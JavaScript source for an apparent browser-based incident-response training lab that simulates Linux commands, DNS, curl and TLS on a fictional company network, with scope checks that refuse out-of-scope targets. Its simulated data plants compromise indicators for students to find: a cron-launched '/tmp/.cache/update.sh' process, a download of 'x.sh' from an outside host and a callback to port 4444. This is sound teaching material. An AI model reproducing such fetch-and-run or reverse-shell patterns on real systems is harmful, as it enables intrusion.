      ? 'analyst  pts/0    10.10.0.5        09:10    0.00s  0.04s  0.00s w\nemeka    pts/1    198.51.100.77    09:05    9:42   0.02s  0.02s -bash'
      : 'analyst  pts/0    10.10.0.7        09:00    0.00s  0.03s  0.00s w';
    return result(` 09:15:42 up  1:15,  ${sh.host === 'web01' ? 2 : 1} users,  load average: 0.31, 0.22, 0.18\nUSER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT\n${rows}\n`);
  },
  who: (c) => {
    const out = COMMANDS.w(c).stdout.split('\n').slice(2).filter(Boolean).map((l) => l.split(/\s+/)).map((p) => `${p[0].padEnd(8)} ${p[1].padEnd(12)} 2026-03-12 ${p[3]} (${p[2]})`);
    return result(out.join('\n') + '\n');
  },
  crontab({ args }) {
    if (args.includes('-u')) return fail('crontab: must be privileged to use -u');
    if (args.includes('-l')) return fail('no crontab for analyst');
    return unsupported('this lab only shows crontab -l. System-wide jobs are in /etc/crontab.');
  },
  apt({ sh, args }) {
    if (args[0] === 'list' && args.includes('--upgradable')) {
      if (sh.host !== 'web01') return result('Listing... Done\n');
      return result(`Listing... Done
nginx/jammy-updates,jammy-security 1.18.0-6ubuntu14.6 amd64 [upgradable from: 1.18.0-6ubuntu14.4]
openssh-server/jammy-updates,jammy-security 1:8.9p1-3ubuntu0.10 amd64 [upgradable from: 1:8.9p1-3ubuntu0.1]
openssl/jammy-updates,jammy-security 3.0.2-0ubuntu1.15 amd64 [upgradable from: 3.0.2-0ubuntu1.10]
sudo/jammy-updates,jammy-security 1.9.9-1ubuntu2.4 amd64 [upgradable from: 1.9.9-1ubuntu2.1]
`);
    }
    if (['update', 'upgrade', 'install', 'remove'].includes(args[0])) return fail('E: Could not open lock file /var/lib/apt/lists/lock - open (13: Permission denied)\nE: Unable to lock directory /var/lib/apt/lists/\nE: Are you root?', 100);
    return unsupported('this lab knows apt list --upgradable.');
  },
};
COMMANDS['apt-get'] = COMMANDS.apt;

function headTail({ m, args, user, stdin }, which) {
  let n = 10;
  const files = [];
  for (let i = 0; i < args.length; i++) {
    const a = args[i];
    if (a === '-n') n = Number(args[++i]);
    else if (/^-n\d+$/.test(a)) n = Number(a.slice(2));
    else if (/^-\d+$/.test(a)) n = Number(a.slice(1));
    else if (a.startsWith('-')) return unsupported(`${which} ${a} is not available here. Use ${which} -n 5 file.`);
    else files.push(a);
  }
  if (!Number.isFinite(n)) return fail(`${which}: invalid number of lines`);
  const take = (t) => {
    const lines = t.split('\n');
    if (lines[lines.length - 1] === '') lines.pop();
    const part = which === 'head' ? lines.slice(0, n) : lines.slice(Math.max(0, lines.length - n));
    return part.length ? part.join('\n') + '\n' : '';
  };
  if (!files.length) return result(take(stdin || ''));
  let out = '';
  for (const f of files) {
    const r = readFile(m, f, user, which);
    if (r.err) return fail(r.err.replace(`${which}: ${f}`, `${which}: cannot open '${f}' for reading`));
    out += (files.length > 1 ? `==> ${f} <==\n` : '') + take(r.text);
  }
  return result(out);
}

function grepCmd({ m, args, user, stdin }) {
  const flags = new Set();
  const rest = [];
  for (const a of args) {
    if (/^-[a-zA-Z]+$/.test(a)) for (const ch of a.slice(1)) flags.add(ch);
    else rest.push(a);
  }
  for (const f of flags) if (!'ivcnoEwrhHlF'.includes(f)) return unsupported(`grep -${f} is not available here. Try -i, -v, -c, -n, -o, -E, -w or -r.`);
  if (!rest.length) return fail('Usage: grep [OPTION]... PATTERNS [FILE]...');
  const [pattern, ...files] = rest;
  let source = pattern;
  if (flags.has('F')) source = pattern.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
  else if (!flags.has('E')) {
    // Basic regular expressions: + ? ( ) { } | are ordinary characters unless escaped.
    source = pattern.replace(/\\([+?(){}|])|([+?(){}|])/g, (_, esc, plain) => (esc ? esc : '\\' + plain));
  }
  if (flags.has('w')) source = `\\b(?:${source})\\b`;
  let re;
  try {
    re = new RegExp(source, flags.has('i') ? 'gi' : 'g');
  } catch {
    re = new RegExp(pattern.replace(/[.*+?^${}()|[\]\\]/g, '\\$&'), flags.has('i') ? 'gi' : 'g');
  }
  const inputs = [];
  const errs = [];
  if (!files.length) inputs.push({ name: '(standard input)', text: stdin || '' });
  for (const f of files) {
    const path = resolvePath(m, f);
    const node = m.fs[path];
    if (node && node.d) {
      if (!flags.has('r')) {
        errs.push(`grep: ${f}: Is a directory`);
        continue;
      }
      walk(m, path, user, (p, n, denied) => {
        if (denied) errs.push(`grep: ${p}: Permission denied`);
        else if (!n.d && n.text !== undefined) {
          if (allowed(n, user, R)) inputs.push({ name: f.replace(/\/$/, '') + p.slice(path.length), text: n.text });
          else errs.push(`grep: ${f.replace(/\/$/, '')}${p.slice(path.length)}: Permission denied`);
        }
      });
      continue;
    }
    const r = readFile(m, f, user, 'grep');
    if (r.err) errs.push(r.err);
    else inputs.push({ name: f, text: r.text });
  }
  const many = inputs.length > 1 || flags.has('r');
  let out = '';
  let found = false;
  for (const inp of inputs) {
    const lines = inp.text.split('\n');
    if (lines[lines.length - 1] === '') lines.pop();
    let count = 0;
    lines.forEach((line, i) => {
      re.lastIndex = 0;
      const hit = re.test(line);
      if (hit === flags.has('v')) return;
      count++;
      found = true;
      if (flags.has('c') || flags.has('l')) return;
      const prefix = (many && !flags.has('h') ? inp.name + ':' : '') + (flags.has('n') ? i + 1 + ':' : '');
      if (flags.has('o') && !flags.has('v')) {
        re.lastIndex = 0;
        for (const mm of line.matchAll(re)) if (mm[0]) out += prefix + mm[0] + '\n';
      } else out += prefix + line + '\n';
    });
    if (flags.has('c')) out += (many && !flags.has('h') ? inp.name + ':' : '') + count + '\n';
    if (flags.has('l') && count) out += inp.name + '\n';
  }
  return result(out, errs.length ? errs.join('\n') + '\n' : '', errs.length && !found ? 2 : found ? 0 : 1);
}

function walk(m, start, user, visit) {
  const node = m.fs[start];
  if (!node) return;
  visit(start, node, false);
  if (!node.d) return;
  if (!allowed(node, user, R) || !allowed(node, user, X)) {
    if (start !== '/') visit(start, node, true);
    return;
  }
  for (const name of children(m.fs, start)) walk(m, (start === '/' ? '' : start) + '/' + name, user, visit);
}

function findCmd({ m, args, user, quiet }) {
  let i = 0;
  const starts = [];
  while (i < args.length && !args[i].startsWith('-')) starts.push(args[i++]);
  if (!starts.length) starts.push('.');
  const tests = [];
  let maxDepth = Infinity;
  while (i < args.length) {
    const a = args[i++];
    const v = args[i++];
    if (a === '-name' || a === '-iname') {
      if (v === undefined) return fail(`find: missing argument to \`${a}'`);
      const re = new RegExp(globRe(v).source, a === '-iname' ? 'i' : '');
      tests.push((p) => re.test(p.split('/').pop()));
    } else if (a === '-type') {
      if (v !== 'f' && v !== 'd') return unsupported('this lab knows find -type f (files) and -type d (folders).');
      tests.push((p, n) => (v === 'd' ? !!n.d : !n.d));
    } else if (a === '-perm') {
      if (['-4000', '/4000', '-u=s', '/u=s'].includes(v)) tests.push((p, n) => !!(n.mode & 0o4000));
      else if (['-002', '/002', '-o+w', '-o=w', '/o+w', '/o=w'].includes(v)) tests.push((p, n) => !!(n.mode & 0o002) && !(n.d && n.mode & 0o1000));
      else return unsupported('this lab knows find -perm -4000 (SUID programs) and find -perm -o+w (writable by everyone).');
    } else if (a === '-user') tests.push((p, n) => n.user === v);
    else if (a === '-maxdepth') maxDepth = Number(v);
    else if (a === '-writable') {
      i--;
      tests.push((p, n) => allowed(n, user, W));
    } else return unsupported(`find ${a} is not available here. Try -name, -type, -perm, -user or -maxdepth.`);
  }
  let out = '';
  let err = '';
  for (const s of starts) {
    const path = resolvePath(m, s);
    if (!m.fs[path]) {
      err += `find: '${s}': No such file or directory\n`;
      continue;
    }
    const depthOf = (p) => (p === path ? 0 : p.slice(path === '/' ? 1 : path.length + 1).split('/').length);
    walk(m, path, user, (p, n, denied) => {
      if (depthOf(p) > maxDepth) return;
      const shown = s === '.' ? '.' + (p === path ? '' : p.slice(path === '/' ? 0 : path.length)) : s.replace(/\/$/, '') + p.slice(path === '/' ? 0 : path.length) || '/';
      const shownPath = s === '/' ? p : shown;
      if (denied) {
        err += `find: '${shownPath}': Permission denied\n`;
        return;
      }
      if (tests.every((t) => t(p, n))) out += shownPath + '\n';
    });
  }
  return result(out, quiet ? '' : err, err ? 1 : 0);
}

function applyMode(mode, arg) {
  if (/^[0-7]{3,4}$/.test(arg)) return parseInt(arg, 8);
  let next = mode;
  for (const clause of arg.split(',')) {
    const mm = /^([ugoa]*)([+\-=])([rwxst]*)$/.exec(clause);
    if (!mm) return null;
    const who = mm[1] || 'a';
    let bits = 0;
    for (const ch of who.replace('a', 'ugo')) {
      const shift = { u: 6, g: 3, o: 0 }[ch];
      for (const p of mm[3]) {
        if (p === 'r') bits |= 4 << shift;
        if (p === 'w') bits |= 2 << shift;
        if (p === 'x') bits |= 1 << shift;
        if (p === 's' && ch === 'u') bits |= 0o4000;
        if (p === 's' && ch === 'g') bits |= 0o2000;
        if (p === 't') bits |= 0o1000;
      }
    }
    if (mm[2] === '+') next |= bits;
    else if (mm[2] === '-') next &= ~bits;
    else {
      let clear = 0;
      for (const ch of who.replace('a', 'ugo')) clear |= 7 << { u: 6, g: 3, o: 0 }[ch];
      next = (next & ~clear) | bits;
    }
  }
  return next;
}

function parseUfwRule(words) {
  const source = (x) => (x === 'any' ? 'Anywhere' : /^\d{1,3}(\.\d{1,3}){3}(\/\d{1,2})?$/.test(x) ? x : null);
  if (words[0] === 'out') {
    const mm = /^to (\S+)(?: port (\d+)(?: proto (tcp|udp))?)?$/.exec(words.slice(1).join(' '));
    if (!mm || !source(mm[1])) return null;
    return { to: mm[2] ? `${source(mm[1])} ${mm[2]}${mm[3] ? '/' + mm[3] : ''}` : source(mm[1]), from: 'Anywhere', dir: 'OUT' };
  }
  if (words[0] === 'in') words = words.slice(1);
  if (words.length === 1) {
    const mm = /^(\d+)(?:\/(tcp|udp))?$/.exec(words[0]);
    if (!mm) return null;
    return { to: mm[1] + '/' + (mm[2] || 'tcp'), from: 'Anywhere', dir: 'IN' };
  }
  const s = words.join(' ');
  let mm = /^from (\S+)(?: to any)?$/.exec(s);
  if (mm) return source(mm[1]) ? { to: 'Anywhere', from: source(mm[1]), dir: 'IN' } : null;
  mm = /^from (\S+) to any port (\d+)(?: proto (tcp|udp))?$/.exec(s);
  if (!mm || !source(mm[1])) return null;
  return { to: mm[2] + '/' + (mm[3] || 'tcp'), from: source(mm[1]), dir: 'IN' };
}

// ---------------------------------------------------------------------------------------------
// Machines in motion: processes, sockets, services, packets
// ---------------------------------------------------------------------------------------------
const PROCESSES = {
  // user, pid, %cpu, %mem, vsz, rss, tty, stat, start, time, command, parent pid
  web01: [
    ['root', 1, '0.0', '0.3', 167744, 11980, '?', 'Ss', '08:00', '0:02', '/sbin/init', 0],
    ['root', 612, '0.0', '0.2', 15432, 9012, '?', 'Ss', '08:00', '0:00', 'sshd: /usr/sbin/sshd -D', 1],
    ['root', 640, '0.0', '0.1', 9496, 2808, '?', 'Ss', '08:00', '0:00', '/usr/sbin/cron -f', 1],
    ['root', 702, '0.0', '0.1', 55204, 1580, '?', 'Ss', '08:00', '0:00', 'nginx: master process /usr/sbin/nginx', 1],
    ['www-data', 703, '0.0', '0.1', 55876, 5420, '?', 'S', '08:00', '0:01', 'nginx: worker process', 702],
    ['mysql', 810, '0.3', '9.8', 2412000, 398112, '?', 'Ssl', '08:00', '1:12', '/usr/sbin/mysqld', 1],
    ['chidi', 1180, '0.0', '0.4', 25040, 16120, '?', 'S', '08:41', '0:00', 'python3 -m http.server 8080', 1],
    ['emeka', 1295, '0.0', '0.1', 10072, 5004, 'pts/1', 'Ss+', '09:05', '0:00', '-bash', 612],
    ['www-data', 1420, '12.5', '0.1', 7376, 3480, '?', 'S', '09:10', '0:43', '/bin/bash /tmp/.cache/update.sh', 640],
    ['analyst', 1502, '0.0', '0.1', 10072, 5120, 'pts/0', 'Ss', '09:10', '0:00', '-bash', 612],
    ['analyst', 1530, '0.0', '0.0', 10876, 3364, 'pts/0', 'R+', '09:15', '0:00', 'ps aux', 1502],
  ],
  lab: [
    ['root', 1, '0.0', '0.2', 167744, 11980, '?', 'Ss', '08:00', '0:01', '/sbin/init', 0],
    ['root', 590, '0.0', '0.1', 15432, 9012, '?', 'Ss', '08:00', '0:00', 'sshd: /usr/sbin/sshd -D', 1],
    ['analyst', 1502, '0.0', '0.1', 10072, 5120, 'pts/0', 'Ss', '09:00', '0:00', '-bash', 1],
    ['analyst', 1530, '0.0', '0.0', 10876, 3364, 'pts/0', 'R+', '09:15', '0:00', 'ps aux', 1502],
  ],
};

const SOCKETS = {
  web01: {
    listen: [
      ['tcp', 'LISTEN', '128', '0.0.0.0:22'],
      ['tcp', 'LISTEN', '511', '0.0.0.0:80'],
      ['tcp', 'LISTEN', '511', '0.0.0.0:443'],
      ['tcp', 'LISTEN', '151', '0.0.0.0:3306'],
      ['tcp', 'LISTEN', '5', '0.0.0.0:8080'],
      ['tcp', 'LISTEN', '100', '127.0.0.1:25'],
      ['udp', 'UNCONN', '0', '127.0.0.53%lo:53'],
    ],
    estab: [
      ['tcp', 'ESTAB', '0', '10.10.0.21:22', '10.10.0.5:50010'],
      ['tcp', 'ESTAB', '0', '10.10.0.21:22', '198.51.100.77:52211'],
      ['tcp', 'ESTAB', '0', '10.10.0.21:45820', '198.51.100.23:80'],
    ],
  },
  lab: {
    listen: [
      ['tcp', 'LISTEN', '128', '0.0.0.0:22'],
      ['udp', 'UNCONN', '0', '127.0.0.53%lo:53'],
    ],
    estab: [['tcp', 'ESTAB', '0', '10.10.0.5:50010', '10.10.0.21:22']],
  },
};

function ssCmd({ sh, args }) {
  const { flags, bad } = parseFlags(args, 'tulnpa');
  if (bad) return unsupported(`ss ${bad} is not available here. Try ss -tuln or ss -tun.`);
  const s = SOCKETS[sh.host];
  const wantT = flags.has('t') || !flags.has('u');
  const wantU = flags.has('u') || !flags.has('t');
  let rows = flags.has('l') ? s.listen : flags.has('a') ? [...s.listen, ...s.estab] : s.estab;
  rows = rows.filter((r) => (r[0] === 'tcp' ? wantT : wantU));
  const lines = rows.map((r) => `${r[0].padEnd(5)} ${r[1].padEnd(6)} 0      ${r[2].padEnd(6)} ${r[3].padStart(19)}  ${(r[4] || (r[0] === 'udp' ? '0.0.0.0:*' : '0.0.0.0:*')).padEnd(20)}`.trimEnd());
  return result('Netid State  Recv-Q Send-Q   Local Address:Port  Peer Address:Port\n' + lines.join('\n') + '\n');
}

const SERVICES = {
  web01: [
    { name: 'cron', desc: 'Regular background program processing daemon', pid: 640, proc: 'cron' },
    { name: 'mysql', desc: 'MySQL Community Server', pid: 810, proc: 'mysqld' },
    { name: 'nginx', desc: 'A high performance web server and a reverse proxy server', pid: 702, proc: 'nginx' },
    { name: 'ssh', desc: 'OpenBSD Secure Shell server', pid: 612, proc: 'sshd' },
    { name: 'ufw', desc: 'Uncomplicated firewall', pid: 300, proc: 'ufw' },
  ],
  lab: [
    { name: 'cron', desc: 'Regular background program processing daemon', pid: 601, proc: 'cron' },
    { name: 'ssh', desc: 'OpenBSD Secure Shell server', pid: 590, proc: 'sshd' },
  ],
};

const PACKETS = [
  '09:16:01.102345 IP 10.10.0.5.50010 > 10.10.0.21.22: Flags [P.], seq 1:53, ack 1, win 501, length 52',
  '09:16:01.140221 IP 10.10.0.21.45820 > 198.51.100.23.80: Flags [P.], seq 1:180, ack 1, win 502, length 179: HTTP: GET /x.sh HTTP/1.1',
  '09:16:01.288310 IP 198.51.100.23.80 > 10.10.0.21.45820: Flags [P.], seq 1:1449, ack 180, win 509, length 1448: HTTP: HTTP/1.1 200 OK',
  '09:16:02.004512 IP 10.10.0.21.51544 > 198.51.100.23.4444: Flags [S], seq 2015, win 64240, length 0',
  '09:16:02.512990 IP 10.10.0.9.53122 > 10.10.0.21.443: Flags [S], seq 88, win 64240, length 0',
  '09:16:02.513101 IP 10.10.0.21.443 > 10.10.0.9.53122: Flags [S.], seq 4410, ack 89, win 65160, length 0',
];

// ---------------------------------------------------------------------------------------------
// Network tools
// ---------------------------------------------------------------------------------------------
function resolveName(name) {
  const n = String(name).replace(/\.$/, '');
  if (/^\d+\.\d+\.\d+\.\d+$/.test(n)) return n;
  const rec = DNS[n] || DNS[n + '.tundemart.internal'];
  return rec && rec.A ? rec.A[0] : null;
}

/** Checks a target before an active tool touches it. Returns { ip } or { error } or { block }. */
function lookupTarget(sh, target, tool = 'ping') {
  const name = String(target).replace(/\/.*$/, '');
  if (/\/\d+$/.test(target) || /-/.test(name.split('.').pop() || '')) {
    return { block: result('', `${NOTE}${tool} refused: ${target} is a whole range of addresses, and the range includes systems that are out of scope. List the in-scope machines one by one.\n`, 1) };
  }
  const ip = resolveName(name);
  if (!ip) {
    return { block: result('', `${tool}: ${name}: Temporary failure in name resolution\n${NOTE}this training network has no internet connection, and the lab DNS does not know that name.\n`, 2) };
  }
  if (ip === '127.0.0.1' || ip === HOSTS[sh.host].ip) return { ip, self: true };
  if (/^192\.0\.2\./.test(ip)) {
    if (PUBLIC_OK.has(name)) {
      if (tool === 'curl' || tool === 'openssl') return { ip, public: true };
      return { block: result('', `${NOTE}${tool} refused: ${name} (${ip}) is outside 10.10.0.0/24, so scope.txt puts it out of scope for probing and scanning. Visiting the public website with curl, as any customer would, and looking up its public DNS records are fine.\n`, 1) };
    }
    return { block: result('', `${NOTE}${tool} refused: ${name} is not listed in scope.txt. Note it in your report instead of testing it.\n`, 1) };
  }
  if (name === 'tundemart-staff-login.example') {
    return { block: result('', `${NOTE}${tool} refused: ${name} (${ip}) is the phishing site from the text message, and it is out of scope. Never open or probe a phishing link from a work machine to see what happens: it can tell the attacker someone took the bait. Look it up with dig or whois instead, which only ask about the name.\n`, 1) };
  }
  if (!ip.startsWith('10.10.0.')) return { block: result('', `${NOTE}${tool} refused: ${name} is outside the lab network and out of scope.\n`, 1) };
  if (!IN_SCOPE.has(ip) && ip !== '10.10.0.5') {
    const known = NAME_OF[ip];
    return { block: result('', `${NOTE}${tool} refused: ${known ? known + ' (' + ip + ')' : ip} is OUT OF SCOPE in scope.txt. Touching it would break your written permission.\n`, 1) };
  }
  return { ip };
}

function pingCmd({ sh, args }) {
  let count = 4;
  const c = args.indexOf('-c');
  if (c >= 0) count = Math.max(1, Math.min(10, Number(args[c + 1]) || 4));
  const target = args.filter((a, i) => !a.startsWith('-') && (c < 0 || i !== c + 1))[0];
  if (!target) return fail('ping: usage error: Destination address required');
  const t = lookupTarget(sh, target, 'ping');
  if (t.block) return t.block;
  if (t.public) return result('', `${NOTE}the public internet is not reachable from this training network.\n`, 1);
  const times = ['0.412', '0.398', '0.405', '0.421', '0.389', '0.402', '0.417', '0.395', '0.408', '0.399'];
  const replies = Array.from({ length: count }, (_, i) => `64 bytes from ${t.ip}: icmp_seq=${i + 1} ttl=64 time=${t.self ? '0.031' : times[i]} ms`);
  const note = c < 0 ? `${NOTE}real ping keeps going until you press Ctrl+C. Here it stops after 4.\n` : '';
  return result(`PING ${target} (${t.ip}) 56(84) bytes of data.\n${replies.join('\n')}\n\n--- ${target} ping statistics ---\n${count} packets transmitted, ${count} received, 0% packet loss, time ${count * 1001 - 1001}ms\n` + note);
}

function digCmd({ args }) {
  let short = false;
  let reverse = null;
  const rest = [];
  let server = null;
  let axfr = false;
  for (let i = 0; i < args.length; i++) {
    if (args[i] === '+short') short = true;
    else if (args[i] === '-x') reverse = args[++i];
    else if (args[i].startsWith('+')) continue;
    else if (args[i].startsWith('@')) server = args[i].slice(1);
    else if (/^axfr$/i.test(args[i])) axfr = true;
    else if (args[i] === '-t' && /^axfr$/i.test(args[i + 1] || '')) (axfr = true), i++;
    else rest.push(args[i]);
  }
  if (axfr) {
    const zone = rest[0];
    if (!zone) return fail('Usage: dig axfr ZONE');
    return result(
      `; <<>> DiG 9.18.28 <<>> axfr ${zone}${server ? ' @' + server : ''}\n;; global options: +cmd\n; Transfer failed.\n` +
      `${NOTE}a zone transfer (AXFR) asks a DNS server for every record in a zone at once. Well-run servers refuse strangers, as this one did, so finding names takes other routes: certificate transparency logs, search engines and educated guesses.\n`
    );
  }
  if (server && !['10.10.0.1', 'gw', 'gw.tundemart.internal'].includes(server)) {
    return unsupported(`this lab answers every DNS question through the router's resolver, 10.10.0.1. Leave out @${server}.`);
  }
  let name = rest[0];
  let type = (rest[1] || 'A').toUpperCase();
  if (reverse) {
    name = reverse.split('.').reverse().join('.') + '.in-addr.arpa';
    type = 'PTR';
  }
  if (!name) return fail('Usage: dig NAME [TYPE]');
  const rec = reverse ? (PTR[reverse] ? { PTR: [PTR[reverse]] } : null) : DNS[name.replace(/\.$/, '')];
  const answers = rec && rec[type] ? rec[type] : [];
  if (short) return result(answers.length ? answers.join('\n') + '\n' : '');
  const fq = name.replace(/\.$/, '') + '.';
  const status = rec ? 'NOERROR' : 'NXDOMAIN';
  let out = `; <<>> DiG 9.18.28 <<>> ${reverse ? '-x ' + reverse : name + (rest[1] ? ' ' + type : '')}\n;; Got answer:\n;; ->>HEADER<<- opcode: QUERY, status: ${status}, id: 4127\n;; flags: qr rd ra; QUERY: 1, ANSWER: ${answers.length}, AUTHORITY: 0, ADDITIONAL: 1\n\n;; QUESTION SECTION:\n;${fq}\t\tIN\t${type}\n`;
  if (answers.length) out += `\n;; ANSWER SECTION:\n` + answers.map((a) => `${fq}\t300\tIN\t${type}\t${a}`).join('\n') + '\n';
  out += `\n;; Query time: 1 msec\n;; SERVER: 10.10.0.1#53(10.10.0.1) (UDP)\n;; WHEN: ${NOW}\n`;
  return result(out, '', status === 'NOERROR' ? 0 : 0);
}

function curlCmd({ sh, args }) {
  let head = false;
  let include = false;
  let follow = false;
  let method = 'GET';
  let url = null;
  let verbose = false;
  let discard = false;
  let data = null;
  const reqHeaders = [];
  for (let i = 0; i < args.length; i++) {
    const a = args[i];
    if (/^-[sSIiLkv]{2,}$/.test(a)) {
      // Combined short options such as -sIL.
      if (a.includes('I')) head = true;
      if (a.includes('i')) include = true;
      if (a.includes('L')) follow = true;
      if (a.includes('v')) verbose = true;
    } else if (a === '-I' || a === '--head') head = true;
    else if (a === '-v' || a === '--verbose') verbose = true;
    else if (a === '-o' || a === '--output') {
      if (args[++i] !== '/dev/null') return unsupported('curl -o can only discard the page here: curl -o /dev/null URL. Saving downloads is turned off in this lab.');
      discard = true;
    }
    else if (a === '-i' || a === '--include') include = true;
    else if (a === '-L' || a === '--location') follow = true;
    else if (a === '-s' || a === '-S' || a === '-k' || a === '--silent') continue;
    else if (a === '-X' || a === '--request') method = (args[++i] || 'GET').toUpperCase();
    else if (a === '-A' || a === '-H' || a === '--header' || a === '-d' || a === '--data' || a === '-b' || a === '--cookie') {
      const value = args[++i] || '';
      if (a === '-b' || a === '--cookie') {
        if (!value.includes('=')) return unsupported('Without an "=", curl -b reads cookies from a file, which this lab does not keep. Send the cookie itself: curl -b "session=VALUE" URL.');
        reqHeaders.push(['Cookie', value]);
      } else if (a === '-d' || a === '--data') {
        method = method === 'GET' ? 'POST' : method;
        data = value;
      } else if (a === '-A') reqHeaders.push(['User-Agent', value]);
      else if (value.includes(':')) reqHeaders.push([value.slice(0, value.indexOf(':')).trim(), value.slice(value.indexOf(':') + 1).trim()]);
    } else if (a.startsWith('-')) return unsupported(`curl ${a} is not available here. Try curl URL, curl -I URL or curl -i URL.`);
    else url = a;
  }
  if (!url) return fail("curl: try 'curl --help' for more information");
  if (head) method = 'HEAD';
  let earlier = '';
  for (let hop = 0; hop < 3; hop++) {
    const u = parseUrl(url);
    if (!u) return fail(`curl: (3) URL rejected: Malformed input to a URL function`);
    const t = lookupTarget(sh, u.host, 'curl');
    if (t.block) return result('', t.block.stderr.replace(/^ping/, 'curl'), 6);
    const res = httpResponse(sh, t, u, method, reqHeaders, method === 'POST' ? data || '' : '');
    if (res.refused) return fail(`curl: (7) Failed to connect to ${u.host} port ${u.port} after 1 ms: Couldn't connect to server`, 7);
    if (res.stop) return result('', NOTE + res.stop + '\n', 1);
    const headText = `HTTP/1.1 ${res.status} ${res.reason}\n` + res.headers.map((h) => `${h[0]}: ${h[1]}`).join('\n') + '\n';
    if (verbose) {
      // A short version of curl -v: the connection, the request headers (>) and the response headers (<).
      const ip = t.self ? HOSTS[sh.host].ip : t.ip;
      const defaultPort = u.port === (u.scheme === 'https' ? 443 : 80);
      const out = [`*   Trying ${ip}:${u.port}...`, `* Connected to ${u.host} (${ip}) port ${u.port}`];
      if (u.scheme === 'https') out.push(ip === '10.10.0.21' ? '* SSL connection using TLSv1.2 / ECDHE-RSA-AES256-GCM-SHA384' : '* SSL connection using TLSv1.3 / TLS_AES_256_GCM_SHA384');
      const ua = reqHeaders.find((h) => h[0].toLowerCase() === 'user-agent');
      const sent = [`${method} ${u.path}${u.query ? '?' + u.query : ''} HTTP/1.1`, `Host: ${u.host}${defaultPort ? '' : ':' + u.port}`, `User-Agent: ${ua ? ua[1] : 'curl/8.5.0'}`, 'Accept: */*'];
      for (const h of reqHeaders) if (h[0].toLowerCase() !== 'user-agent') sent.push(`${h[0]}: ${h[1]}`);
      if (data !== null) sent.push('Content-Type: application/x-www-form-urlencoded', `Content-Length: ${utf8(data).length}`);
      out.push(...sent.map((l) => '> ' + l), '>');
      out.push(...headText.trimEnd().split('\n').map((l) => '< ' + l), '<');
      earlier += out.join('\n') + '\n';
      if (follow && res.status >= 300 && res.status < 400) {
        const location = res.headers.find((h) => h[0] === 'Location')[1];
        url = location.startsWith('/') ? `${u.scheme}://${u.host}${defaultPort ? '' : ':' + u.port}${location}` : location;
        continue;
      }
      return result(earlier + (method === 'HEAD' || discard ? '' : res.body));
    }
    if (follow && res.status >= 300 && res.status < 400) {
      // Like the real curl -L, show each hop's headers when headers are asked for.
      if (method === 'HEAD' || include) earlier += headText + '\n';
      const location = res.headers.find((h) => h[0] === 'Location')[1];
      url = location.startsWith('/') ? `${u.scheme}://${u.host}${u.port === (u.scheme === 'https' ? 443 : 80) ? '' : ':' + u.port}${location}` : location;
      continue;
    }
    if (method === 'HEAD') return result(earlier + headText + '\n');
    return result(earlier + (include ? headText + '\n' : '') + (discard ? '' : res.body));
  }
  return fail('curl: (47) Maximum (3) redirects followed', 47);
}

// TLS as each lab server offers it. The shop still accepts TLS 1.0 and 1.1 (nginx ssl_protocols).
const INTERNAL_CA = 'C = NG, O = TundeMart Ltd, CN = TundeMart Internal CA';
const CA_CERT = { s: INTERNAL_CA, i: INTERNAL_CA, key: 'rsaEncryption, 4096', sig: 'RSA-SHA256', from: 'Jan 10 00:00:00 2024 GMT', to: 'Jan  9 23:59:59 2034 GMT' };
const TLS_SITES = {
  '10.10.0.21': {
    versions: ['TLSv1', 'TLSv1.1', 'TLSv1.2'],
    chain: [{ s: 'CN = shop.tundemart.internal', i: INTERNAL_CA, key: 'rsaEncryption, 2048', sig: 'RSA-SHA256', from: 'Mar 28 00:00:00 2025 GMT', to: 'Mar 28 23:59:59 2026 GMT' }, CA_CERT],
    bits: 2048,
    sigType: 'RSA-PSS',
  },
  '10.10.0.22': {
    versions: ['TLSv1.2', 'TLSv1.3'],
    chain: [{ s: 'CN = staging.tundemart.internal', i: INTERNAL_CA, key: 'id-ecPublicKey, 256', sig: 'RSA-SHA256', from: 'Jan 15 00:00:00 2026 GMT', to: 'Jan 15 23:59:59 2027 GMT' }, CA_CERT],
    bits: 256,
    sigType: 'ECDSA',
  },
  public: {
    versions: ['TLSv1.2', 'TLSv1.3'],
    chain: [
      { s: 'CN = tundemart.example', i: "C = US, O = Let's Encrypt, CN = R11", key: 'rsaEncryption, 2048', sig: 'RSA-SHA256', from: 'Feb  1 00:00:00 2026 GMT', to: 'May  2 23:59:59 2026 GMT' },
      { s: "C = US, O = Let's Encrypt, CN = R11", i: 'C = US, O = Internet Security Research Group, CN = ISRG Root X1', key: 'rsaEncryption, 2048', sig: 'RSA-SHA256', from: 'Mar 13 00:00:00 2024 GMT', to: 'Mar 12 23:59:59 2027 GMT' },
    ],
    bits: 2048,
    sigType: 'RSA-PSS',
  },
};
const TLS_CIPHER = { 'TLSv1.3': 'TLS_AES_256_GCM_SHA384', 'TLSv1.2': 'ECDHE-RSA-AES256-GCM-SHA384', 'TLSv1.1': 'ECDHE-RSA-AES256-SHA', TLSv1: 'ECDHE-RSA-AES256-SHA' };

function opensslCmd({ sh, m, args, user, stdin }) {
  const sub = args[0];
  const rest = args.slice(1);
  if (!sub) return fail('usage: openssl COMMAND [options]. This lab knows: openssl version, openssl dgst, openssl rand, openssl s_client');
  if (sub === 'version') return result('OpenSSL 3.0.2 15 Mar 2022 (Library: OpenSSL 3.0.2 15 Mar 2022)\n');
  if (sub === 'rand') {
    const hex = rest.includes('-hex');
    const b64 = rest.includes('-base64');
    const n = Number(rest.filter((a) => !a.startsWith('-')).pop());
    if (!Number.isInteger(n) || n < 1 || n > 1024) return fail('openssl rand: give a number of bytes from 1 to 1024, for example: openssl rand -hex 32');
    if (!hex && !b64) return unsupported('openssl rand prints raw bytes unless you ask for text: use openssl rand -hex 32 or openssl rand -base64 32.');
    const bytes = new Uint8Array(n);
    globalThis.crypto.getRandomValues(bytes);
    if (hex) return result(toHex(bytes) + '\n');
    let bin = '';
    for (const b of bytes) bin += String.fromCharCode(b);
    return result((btoa(bin).match(/.{1,64}/g) || ['']).join('\n') + '\n');
  }
  if (sub === 'dgst') {
    let key = null;
    const files = [];
    for (let i = 0; i < rest.length; i++) {
      const a = rest[i];
      if (a === '-sha256') continue;
      if (a === '-hmac') key = rest[++i] ?? '';
      else if (a.startsWith('-')) return unsupported(`openssl dgst ${a} is not available here. This lab knows openssl dgst -sha256 FILE, and -hmac KEY for a keyed fingerprint.`);
      else files.push(a);
    }
    const name = key === null ? 'SHA2-256' : 'HMAC-SHA2-256';
    const digest = (text) => (key === null ? sha256Hex(text) : hmacSha256Hex(key, text));
